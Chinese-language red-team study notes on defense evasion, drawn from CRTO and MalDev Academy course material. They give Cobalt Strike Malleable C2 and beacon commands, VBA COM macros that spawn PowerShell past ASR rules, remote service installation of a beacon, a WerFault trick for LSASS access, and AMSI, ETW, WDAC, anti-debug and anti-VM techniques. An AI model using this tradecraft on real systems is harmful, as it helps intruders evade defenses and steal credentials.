# 05 - 防御规避 (Defense Evasion)

> 来源: CRTO I Ch25 (Microsoft Defender), CRTO I Ch26 (AppLocker), CRTO II Ch5/Ch6/Ch7, MalDev Academy Modules 10/20-25/51-62/70-81/90-91

---

## 检测机制概述

### 安全产品检测方式

Microsoft Defender 是 Windows 预装的防病毒产品，其检测能力有三个维度：

1. **磁盘检测 (On-disk)** — 扫描写入磁盘的文件，匹配已知恶意签名
2. **内存检测 (In-memory)** — 扫描运行中进程的内存区域，查找恶意代码特征
3. **行为检测 (Behavioural)** — 监控进程行为模式（父/子关系、API调用链、网络连接等）

### MalDev Academy Module 10 — 检测机制基础

- **静态检测**: 基于文件哈希、字节序列、字符串匹配的签名检测
- **启发式检测**: 基于代码结构、API调用模式的行为分析
- **沙箱检测**: 在隔离环境中模拟执行，观察恶意行为
- **云检测**: 将样本上传到云端进行更深入分析

### Cobalt Strike 载荷结构

```
反射加载器 (Reflective Loader)
    ↓
Shellcode (位置无关代码)
    ↓
Beacon DLL (核心Payload)
```

- Malleable C2 配置文件设置（如回调地址）在生成载荷时写入 DLL
- 生成 EXE/DLL/PowerShell 工件时，Beacon shellcode 被生成、XOR 加密后嵌入
- 工件本身充当"简单"的 shellcode 注入器
- 流程: XOR加密Shellcode → 分配RW内存 → 解码Shellcode → 写入内存 → 更改内存保护 → 创建线程

---

## Microsoft Defender 对抗

### Artifact Kit — 磁盘检测绕过

Artifact Kit 包含载荷工件的源代码，用于开发沙箱安全的工件。提供的绕过技术：

- **mailslot** — 通过 mailslot 读取 shellcode
- **peek** — 使用 Sleep、PeekMessage 和 GetTickCount 组合
- **pipe** — 通过命名管道读取 shellcode
- **readfile** — 工件从磁盘读取自身并查找嵌入的 shellcode

**迭代过程**:
1. 使用 ThreatCheck 扫描工件，识别触发静态签名的字节
2. 在 Ghidra/IDA 中定位对应代码
3. 修改 Artifact Kit 源码（如改变 XOR 循环、管道名称等）
4. 重新编译并再次扫描
5. 重复直到所有检测被移除

### Malleable C2 — 内存检测绕过

四个关键配置：

| 配置 | 说明 |
|------|------|
| `set userwx "false"` | 反射加载器将 Beacon DLL 分配为 RW/RX 而非 RWX |
| `set cleanup "true"` | Beacon 加载后释放反射加载器内存，移除其指示器 |
| `set module_x64 "xpsservices.dll"` | 伪装内存区域为由合法 DLL 支持 |
| `transform-x64 { strrep ... }` | 字符串替换，移除 "beacon.x64.dll"、"ReflectiveLoader" 等 |

**示例 Malleable C2 stage 块配置**:
```
stage {
    set userwx "false";
    set cleanup "true";
    set module_x64 "xpsservices.dll";
    set sleep_mask "true";

    transform-x64 {
        strrep "beacon.x64.dll" "data.dll";
        strrep "ReflectiveLoader" "LoadData";
    }
}
```

### Resource Kit — AMSI 绕过

AMSI (反恶意软件扫描接口) 被 PowerShell、VBScript、JavaScript、VBA 等使用。

- **ThreatCheck 限制**: 只能扫描"顶层"，无法模拟 PowerShell 引擎内部的执行层
- **硬件断点绕过** (HWBP AMSI Bypass): 利用硬件断点绕过 AMSI 扫描
- **amsi_disable**: Cobalt Strike Malleable C2 的 `set amsi_disable "true"` 使用内存补丁在生成进程中禁用 AMSI（仅适用于 execute-assembly、powerpick、psinject）

### 行为检测对抗

**Spawnto 更改**:
```
beacon> spawnto x64 %windir%\sysnative\dllhost.exe
beacon> spawnto x86 %windir%\syswow64\dllhost.exe
```
- 避免使用默认的 rundll32.exe
- Malleable C2 中通过 `post-ex` 块的 `spawnto_x64/x86` 设置
- PsExec 横向移动时使用 `ak-settings spawnto_x64` 覆盖

**PPID 欺骗**:
```
beacon> ppid 2704    # 设置 explorer 为父进程
```
- 使生成的子进程看起来像合法进程的子进程
- 通过 STARTUPINFOEX + PROC_THREAD_ATTRIBUTE_PARENT_PROCESS 实现

**命令行伪造**:
```
beacon> argue C:\Windows\system32\cmd.exe /c ping 127.0.0.1 -n 10
```
- 在 PEB 中覆盖 RTL_USER_PROCESS_PARAMETERS
- 伪造参数应与真实参数长度相同或更长
- 不影响 runu/spawnu/runas/spawnas/post-ex jobs

### Session Prepping (会话准备)

**策略**: 将 Beacon 迁移到符合当前上下文的进程中。

**示例 — 通过浏览器进程隐身 (钓鱼场景)**:
1. 通过钓鱼邮件投递武器化 Word 文档
2. 定位正在运行的 Edge/IE/Chrome 实例
3. 将 Beacon payload 注入浏览器进程
4. 浏览器设计上就会建立出站 HTTP/S 连接
5. 浏览器会为每个标签页合法生成新子进程

**示例 — 系统级隐藏**:
```
beacon> inject 2796 x64 smb     # 注入到 amazon-ssm-agent.exe
beacon> spawnto x64 %ProgramFiles%\Amazon\SSM\ssm-agent-worker.exe
```
- 将 Beacon 隐藏在第三方服务进程中
- 核心 Windows 进程 (services.exe, svchost.exe) 通常受保护

### Image Load Events (映像加载事件)

- `execute-assembly` 会加载 .NET CLR (clr.dll)
- 原生二进制文件加载 CLR 是异常行为
- **解决方案**: 将 spawnto 设置为 .NET 程序集（如 MSBuild.exe、csc.exe）
- Mimikatz 等工具加载加密 DLL 也是检测点

### Named Pipes (命名管道)

默认管道名:
- 后渗透: `postex_####`
- SSH agent: `postex_ssh_####`
- SMB Beacon: `msagent_##`

**混淆**:
```
post-ex {
    set pipename "totally_not_beacon, legitPipe_##";
}
```
- 使用合法应用程序的管道名（如 Chrome 的 "mojo"）
- 确保 ppid 和 spawnto 与管道名上下文匹配

### ETW (Event Tracing for Windows)

- Windows 的事件跟踪机制
- .NET 程序集的 ETW 可以提供代码执行的详细遥测
- 可被 .NET 反序列化攻击等触发
- 绕过: Patch EtwEventWrite 函数、使用内存补丁

---

## 载荷混淆技术

### MalDev Module 20 — 静态分析规避

Microsoft Defender 静态分析关注的要素:
- 导入表 (IAT) 中的敏感 API
- 已知恶意字节序列
- PE 头特征
- 字符串特征

### MalDev Module 21 — IPv4/IPv6 混淆

- 将 shellcode 编码为 IPv4/IPv6 地址数组
- 运行时解码还原
- 可绕过基于内容的静态检测

### MalDev Module 22 — MAC 地址混淆

- 将 shellcode 编码为 MAC 地址数组
- 每个 MAC 地址 6 字节，容纳实际的 shellcode 数据
- 降低静态检测率

### MalDev Module 23 — UUID 混淆

- 将 shellcode 编码为 UUID 字符串数组
- UUID 格式: `xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx`
- 利用 UUID 广泛使用的特性降低可疑性

### MalDev Module 24-25 — HellShell / MiniShell

**HellShell**: MalDev Academy 自定义加密/混淆 shellcode 工具
**MiniShell**: 轻量级 shellcode 生成器，减少二进制体积和特征

---

## IAT 隐藏与混淆 (MalDev Modules 51-57)

### Module 51 — String Hashing

- 将 API 名称字符串替换为哈希值
- 使用编译期或运行时哈希算法
- 防止字符串静态分析提取 API 名称

### Module 52-53 — 自定义 GetProcAddress / GetModuleHandle

```c
// 自定义 GetProcAddress 实现
FARPROC CustomGetProcAddress(HMODULE hModule, LPCSTR lpProcName) {
    PIMAGE_DOS_HEADER pDosHeader = (PIMAGE_DOS_HEADER)hModule;
    PIMAGE_NT_HEADERS pNtHeaders = (PIMAGE_NT_HEADERS)((BYTE*)hModule + pDosHeader->e_lfanew);
    PIMAGE_EXPORT_DIRECTORY pExportDir = ...;
    // 遍历导出表查找函数
}
```

- 避免调用 kernel32!GetProcAddress（可被 Hook）
- 手动解析 PE 导出表

### Module 54 — 自定义 GetModuleHandle

- 通过 PEB (Process Environment Block) 遍历加载模块列表
- PEB→Ldr→InMemoryOrderModuleList
- 避免调用 kernel32!GetModuleHandle

### Module 55 — API Hashing

- 将 API 名称哈希后按哈希值查找
- 常用哈希算法: DJB2, CRC32, MurmurHash
- 解密和注入时使用哈希值而非明文 API 名

### Module 56 — 自定义伪句柄 (Pseudo Handles)

- 使用 NtCurrentProcess() 和 NtCurrentThread() 伪句柄
- 避免调用 OpenProcess/OpenThread 创建可疑句柄

### Module 57 — 编译期 API Hashing

- 在编译时计算 API 名称哈希值
- 减少运行时计算，提高性能
- 进一步减小二进制体积

---

## IAT Camouflage (MalDev Module 80)

- 将 IAT 中的敏感 API 替换为无害 API
- 在运行时动态解析真实 API 地址
- 使 PE 文件静态分析时 IAT 看起来正常
- 典型替换: VirtualAlloc → HeapAlloc (编译期), 运行时解析真实 VirtualAlloc

---

## 绕过杀毒软件 (MalDev Module 81 — Bypassing AVs)

综合策略:
1. **多重混淆**: 组合使用多种编码/加密
2. **动态 API 解析**: 避免 IAT 暴露敏感 API
3. **内存操作优化**: 避免 RWX 权限
4. **环境感知**: 检测沙箱/虚拟环境后延迟执行
5. **代码签名**: 使用有效或被盗证书签名
6. **进程注入**: 将恶意代码注入合法进程

---

## API Hooking (MalDev Modules 58-62)

### Module 58 — API Hooking 简介

- 拦截对特定 API 的调用
- 常用于 EDR/AV 的用户态 Hook
- 目标 API: NtAllocateVirtualMemory, NtWriteVirtualMemory, NtCreateThreadEx 等

### Module 59 — Detours Library

Microsoft Detours:
```c
// 使用 Detours Hook MessageBoxW
DetourTransactionBegin();
DetourUpdateThread(GetCurrentThread());
DetourAttach(&(PVOID&)OriginalMessageBoxW, HookedMessageBoxW);
DetourTransactionCommit();
```

### Module 60 — Minhook Library

- 轻量级 API Hooking 库
- 支持 x86/x64
- 使用 trampoline 实现 Hook

### Module 61 — 自定义 Trampoline

- 手动实现 inline hook
- 修改函数开头的字节 (mov rax, addr; jmp rax)
- 需要保存原始指令以恢复

### Module 62 — Windows API 实现

- 使用 Windows 原生机制实现 API Hooking
- 如 IAT Hooking、EAT Hooking
- Windows 调试 API 等

---

## 后渗透行为分析 (CRTO II Ch5)

### SpawnTo / PPID 伪造 / 命令行伪造

**SpawnTo 控制**:
```
beacon> spawnto x64 %windir%\sysnative\notepad.exe
beacon> spawnto x86 %windir%\syswow64\notepad.exe
```

**PPID 欺骗**:
- `ppid <PID>`: 设置所有后渗透命令的父进程
- 覆盖 shell、run、execute-assembly、shspawn 等
- 实现: STARTUPINFOEX + PROC_THREAD_ATTRIBUTE_PARENT_PROCESS

**命令行伪造**:
- `argue <command> <fake args>`: 伪造命令行参数
- 实现: 覆盖 PEB 中的 RTL_USER_PROCESS_PARAMETERS
- 限制: 不适用 runu/spawnu/runas/spawnas

### Session Prepping (会话准备)

| 场景 | 策略 |
|------|------|
| 钓鱼初始入侵 | 注入浏览器进程 (Edge/Chrome/IE) |
| 横向移动 (PsExec) | 迁移到用户空间进程或第三方服务 |
| SYSTEM 级别持久 | 隐藏为第三方服务子进程 |

### Image Load Events

- `execute-assembly` 会触发原生二进制加载 CLR (clr.dll)
- 将 spawnto 设置为 .NET 程序集可避免此检测
- Mimikatz 等工具的 DLL 加载也可被追踪

### ETW (Event Tracing for Windows)

- Windows 内置的事件跟踪
- 记录 .NET 运行时事件、进程创建、网络连接等
- 绕过: Hook EtwEventWrite、禁用 ETW 提供程序

### RWX Cleanup

```
stage {
    set userwx "false";    # 使用 RW → RX 而非 RWX
    set cleanup "true";     # 清理反射加载器内存区域
}
```
- 防止内存扫描器发现 RWX 内存区域
- 释放反射加载器以移除其特征

### Sleep Mask Kit

- Beacon 在睡眠期间 XOR 混淆自身内存
- 使用 13 字节随机密钥
- 自定义 Sleep Mask 避免默认实现的 YARA 签名暴露
- 构建: `./build.sh /tmp/sleepmask` → 加载 sleepmask.cna

### Thread Stack Spoofing (线程栈欺骗)

- 隐藏调用栈中对 shellcode 的引用
- 通过 Artifact Kit 启用: `./build.sh pipe VirtualAlloc 271360 5 true true /tmp/dist`
- 实现: Hook Sleep 函数，使用 trampoline + Fiber API
- 替换栈上的返回地址，防止栈回溯

---

## ASR 绕过 (CRTO II Ch6 — Attack Surface Reduction)

ASR 规则列表（重点关注的）:
| GUID | 规则 |
|------|------|
| d4f940ab-... | 阻止所有 Office 应用程序创建子进程 |
| 9e6c4e1f-... | 阻止从 LSASS 窃取凭据 |
| d1e49aac-... | 阻止 Office 应用程序向其他进程注入代码 |
| 75668c1f-... | 阻止源自 PsExec 和 WMI 命令的进程创建 |
| 92e97fa1-... | 阻止 Office 宏调用 Win32 API |

**枚举 ASR 规则**:
```
# GPO 枚举
Get-DomainGPO -Name ASR -Properties GpcFileSysPath
# 注册表枚举
reg query x64 HKLM\Software\Policies\Microsoft\Windows Defender\Windows Defender Exploit Guard\ASR\Rules
# PowerShell 枚举
Get-MpPreference | select -expand AttackSurfaceReductionRules_Ids
```

### 阻止子进程绕过

**COM 绕过** — MMC20.Application:
```vba
Sub Exec()
    Dim mmc As Object
    Set mmc = CreateObject("MMC20.Application")
    mmc.Document.ActiveView.ExecuteShellCommand "powershell", "", "", "7"
    Set mmc = Nothing
End Sub
```

**COM 绕过** — ShellWindows:
```vba
Sub Exec()
    Dim com As Object
    Set com = GetObject("new:9BA05972-F6A8-11CF-A442-00A0C90A8F39")
    com.Item.Document.Application.ShellExecute "powershell", "", "", Null, 0
    Set com = Nothing
End Sub
```

**LOLBAS** — MSBuild:
- msbuild.exe 在 ASR 子进程阻止规则下仍然可用
- 从 .csproj/xml 文件执行内联 C# 代码
- 需要将代码写入磁盘（确保之后删除）

### 阻止 Win32 API 绕过

- **GadgetToJScript (G2JS)**: 绕过 VBA 中直接 P/Invoke 的限制
- 将 C# 代码转换为 VBA/VBS/JS payload
- 利用 .NET 的 BinaryFormatter 反序列化实现间接 API 调用

### 阻止代码注入绕过

- CreateRemoteThread 被阻止，但内存分配和写入仍可进行
- **替代注入方法**: QueueUserAPC (APC 注入)
- 使用 G2JS 时注意: 不支持内联声明 (如 `out _`)

### 阻止 PsExec/WMI 绕过

**PsExec 绕过**:
- ASR 仅阻止 Sysinternals PsExec 实现
- 手动创建并启动服务仍可工作
```
beacon> cd \\wkstn-2\admin$
beacon> upload /root/beacon-svc.exe
beacon> run sc \\wkstn-2 create RandoService binPath= C:\Windows\beacon-svc.exe
beacon> run sc \\wkstn-2 start RandoService
```

**WMI 绕过**:
- WmiPrvSE.exe 生成子进程被阻止
- 使用 **SharpWMI + VBScript 事件订阅**:
  1. 通过 G2JS 生成 VBS payload
  2. 使用 SharpWMI 创建 ActiveScriptEventConsumer
  3. VBS 由 scrcons.exe 执行（不受子进程阻止限制）
  4. 执行后尽快从 scrcons.exe 迁移

### 阻止 LSASS 凭据窃取绕过

- ASR 阻止以 PROCESS_VM_READ 权限打开 LSASS 句柄
- **WerFault 绕过**: 将 spawnto 设置为 WerFault.exe
```
beacon> spawnto x64 C:\Windows\System32\WerFault.exe
```
- WerFault (Windows Error Reporting) 不被阻止访问 LSASS

---

## WDAC 绕过 (CRTO II Ch7)

### WDAC 策略枚举

```
# GPO 枚举
Get-DomainGPO -Name *WDAC* -Properties GpcFileSysPath
# 提取 p7b 策略文件
download \\domain\SYSVOL\domain\SIPolicy.p7b
# 解析为 XML
ConvertTo-CIPolicy -BinaryFilePath SIPolicy.p7b -XmlFilePath policy.xml
```

WDAC 信任规则类型:
| 类型 | 说明 |
|------|------|
| Hash | 基于哈希值允许 |
| FileName | 基于原始文件名允许 |
| FilePath | 基于路径位置允许 |
| Publisher | 基于签名证书允许 |

### LOLBAS

- Microsoft 积极维护[推荐阻止列表](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/microsoft-recommended-block-rules)
- 枚举 WDAC 策略后查找未被阻止的 LOLBAS
- 参考: [Ultimate WDAC Bypass List](https://github.com/bohops/UltimateWDACBypassList)

### 通配符路径

- `FilePath="%OSDRIVE%\Temp\*"` 允许 Temp 目录所有内容
- **Runtime FilePath Rule Protection**: 默认要求路径仅管理员可写
- 如果禁用此保护: 标准用户可写路径也能用于 WDAC 绕过

### 用户可修改二进制

- 策略允许特定路径的未签名应用
- 如果 DACL 允许用户修改/替换该文件
- 替换为恶意二进制（需 Runtime FilePath Rule Protection 禁用）

### 信任签名者

**Leaf Certificate**: 信任单个签名证书
**PCA (Private CA)**: 信任 CA 颁发的所有代码签名证书

**利用 ADCS 获取签名证书**:
```
# 生成密钥对
keytool -genkey -alias server -keyalg RSA -keysize 2048 -keystore keystore.jks
# 生成 CSR
keytool -certreq -alias server -file req.csr -keystore keystore.jks
# 通过 Web Enrollment 提交 CSR
# 下载证书链，导入 keystore
keytool -import -trustcacerts -alias server -file certnew.p7b -keystore keystore.jks
```

**Malleable C2 代码签名**:
```
code-signer {
    set keystore "keystore.jks";
    set password "password";
    set alias "server";
}
```

### 漏洞利用

- 受信任应用中的反射/反序列化漏洞
- DLL 劫持通常不会绕过 WDAC（WDAC 确保受信任应用不加载不受信任模块）
- 代码在受信任应用"内部"执行的漏洞类型最有效
- 示例: .NET 应用使用 `Assembly.Load(bytes)` 加载用户提供的程序集

---

## Block DLL Policy (MalDev Module 90)

- Windows 10 1809+ 引入
- 防止非 Microsoft 签名的 DLL 加载到受保护进程中
- 适用于 LSASS、services.exe 等
- 绕过:
  - 使用 Microsoft 签名的 DLL 进行劫持
  - 避免注入受 Block DLL Policy 保护的进程
  - 使用完全在内存中的技术（反射加载、shellcode 注入）

---

## 反分析技术 (MalDev Modules 70-75)

### Module 71 — 反调试

| 技术 | 实现 |
|------|------|
| IsDebuggerPresent | 检查 PEB→BeingDebugged 标志 |
| NtGlobalFlag | 检查 PEB→NtGlobalFlag (0x70 表示调试) |
| CheckRemoteDebuggerPresent | 检查远程调试器 |
| NtQueryInformationProcess | ProcessDebugPort (0x7) 查询调试端口 |
| 时间检测 | RDTSC/QueryPerformanceCounter 测量执行时间差异 |
| CloseHandle 异常 | 对无效句柄调用 CloseHandle 触发异常（仅调试器） |
| 断点检测 | 扫描代码中 0xCC (INT3) 断点 |
| TLS 回调 | 在入口点前执行的反调试检查 |

### Module 72 — 自删除 (Self-Deletion)

- 运行后从磁盘删除自身
- 技术: `FILE_FLAG_DELETE_ON_CLOSE` + 在关闭句柄前创建新进程
- 使取证分析更困难

### Module 73 — 反虚拟机

| 技术 | 检测目标 |
|------|----------|
| 注册表检查 | HKLM\HARDWARE\DESCRIPTION\System\BIOS 中的 VM 字符串 |
| 进程检查 | VBoxService.exe, vmtoolsd.exe, vmwaretray.exe |
| MAC 地址 | VMware 默认 00:05:69/00:0C:29/00:50:56; VirtualBox 08:00:27 |
| CPUID | Hypervisor 位检测 |
| 硬盘名称 | VBOX, VMWARE, QEMU, VIRTUAL |
| 驱动文件 | vmmouse.sys, vmxnet.sys, vboxguest.sys |

### Module 74 — 延迟执行

- **Sleep**: 简单延迟，容易被沙箱加速/跳过
- **GetTickCount 循环**: 更可靠的延迟
- **WaitForSingleObject**: 在事件上等待
- **大循环**: 计算密集型延迟，沙箱超时
- **NtDelayExecution**: 系统调用级延迟

### Module 75 — API Hammering

- 在恶意行为前调用大量无害 API
- 消耗沙箱执行时间或资源
- 使行为分析器产生大量噪音数据
- 常用 API: DrawText, CreateWindow, 渲染相关函数

---

## 二进制熵减少 (MalDev Module 76)

- 高熵 = 加密/压缩内容的标志 = 可疑
- 技术:
  - 使用低熵编码方案 (Base64, 英语单词编码)
  - 预计算并在编译期嵌入数据
  - 使用系统 DLL 中已有的字节序列
  - 分阶段解密 (每段使用不同密钥)
  - 添加英文无害字符串提高合法比例

---

## CRT 移除 (MalDev Module 79)

- 移除 C Runtime Library 依赖
- 减小二进制体积（无 CRT 初始化代码）
- 移除 CRT 指纹特征
- 使用 `/NODEFAULTLIB` 链接器选项
- 手动实现必要的 CRT 函数 (memcpy, memset, strlen 等)
- 入口点设为自定义函数而非 main/WinMain

---

## NtCreateUserProcess 深入 (MalDev Module 91)

- `NtCreateUserProcess` 是 `CreateProcess` 的底层内核调用
- 提供更细粒度的进程创建控制
- 可用于直接控制进程初始化参数
- 绕过通过 `CreateProcess` 的用户态 Hook
- 配合 PPID 欺骗和命令行伪造实现更隐蔽的进程创建

---

## 工具速查

| 工具 | 用途 |
|------|------|
| ThreatCheck | 扫描二进制/脚本中的 Defender 签名 |
| Artifact Kit | 自定义 Cobalt Strike 工件 |
| Resource Kit | 自定义脚本载荷模板 |
| Sleep Mask Kit | 自定义 Beacon 内存混淆 |
| GadgetToJScript | C# 转 VBA/VBS/JS |
| SharpWMI | WMI 事件订阅操作 |
| Process Hacker | 进程内存检查和分析 |
| YARA | 内存模式匹配扫描 |
| Ghidra / IDA | 逆向分析 |
| CIPolicyParser | WDAC 策略解析 |
| keytool / signtool | 证书管理和代码签名 |

---

## OPSEC 注意事项汇总

1. **文件写入**: 尽可能避免，若必须则使用安全位置 (C:\Windows\Tasks, C:\Windows\Temp)
2. **RWX 内存**: 使用 RW → RX 而非 RWX，配置 `userwx "false"`
3. **反射加载器残留**: 配置 `cleanup "true"`
4. **spawnto 默认值**: 避免 rundll32，选择符合上下文的进程
5. **PPID**: 确保子进程的父进程合理
6. **命名管道**: 修改默认管道名称
7. **Sleep 时间**: 过低会降低隐蔽性，过高影响交互
8. **AMSI 还原**: 使用 xp_cmdshell 后恢复原始配置
9. **凭证缓存**: 避免不必要地缓存凭据
10. **网络连接**: 确保宿主进程的网络连接合理
